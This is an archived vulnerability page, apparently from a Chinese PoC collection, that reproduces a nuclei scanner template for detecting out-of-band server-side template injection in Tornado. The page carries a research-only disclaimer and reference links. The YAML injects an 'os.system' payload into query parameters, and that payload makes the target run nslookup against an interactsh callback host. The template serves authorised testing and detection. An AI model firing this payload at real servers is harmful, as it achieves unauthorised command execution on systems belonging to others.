---
title: 'tornado-oob: Tornado - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Tornado
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/tornado-oob.yaml
biupoc_url: https://poc.biu.life/ti/L1Si64yKLBmjZKQUZKD8v2yn2X3auViVyQP-mq7kSvefhiQm2H9WwwNEbxRsys2GzbuNf5v83lbGuqLoS9DSQ21PP9RzCbI5
references:
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-python-tornado
- https://ajinabraham.com/blog/server-side-template-injection-in-tornado
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context
- https://grimthereaperteam.medium.com/server-side-template-injection-ssti-2d4d5012079b
- https://gosecure.github.io/template-injection-workshop/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/tornado-out-of-band-template-injection-ssti-scanner
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-python-tornado
---

# tornado-oob: Tornado - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/L1Si64yKLBmjZKQUZKD8v2yn2X3auViVyQP-mq7kSvefhiQm2H9WwwNEbxRsys2GzbuNf5v83lbGuqLoS9DSQ21PP9RzCbI5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tornado
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: tornado-oob

info:
  name: Tornado - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://www.tornadoweb.org/en/stable/guide/templates.html
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{%25import+os%25}{{os.system('nslookup+-type=SRV+{{interactsh-url}}')}}"

    skip-variables-check: true

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a00473045022100ef552da7b24cf291c71de4542e1b494c6a306c6b88adb7b66b32f99c8f9cbe3e022008c70d80e9a943ca671b48b9feafc2a52d143ab2dc4e4a1d119adde22c11a97b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tornado-oob-tornado-out-of-band-template-injection.yaml`](../../pocs/2025/2025_tornado-oob-tornado-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/tornado-oob.yaml
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-python-tornado
- https://ajinabraham.com/blog/server-side-template-injection-in-tornado
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context
- https://grimthereaperteam.medium.com/server-side-template-injection-ssti-2d4d5012079b
- https://gosecure.github.io/template-injection-workshop/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/tornado-out-of-band-template-injection-ssti-scanner
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-python-tornado
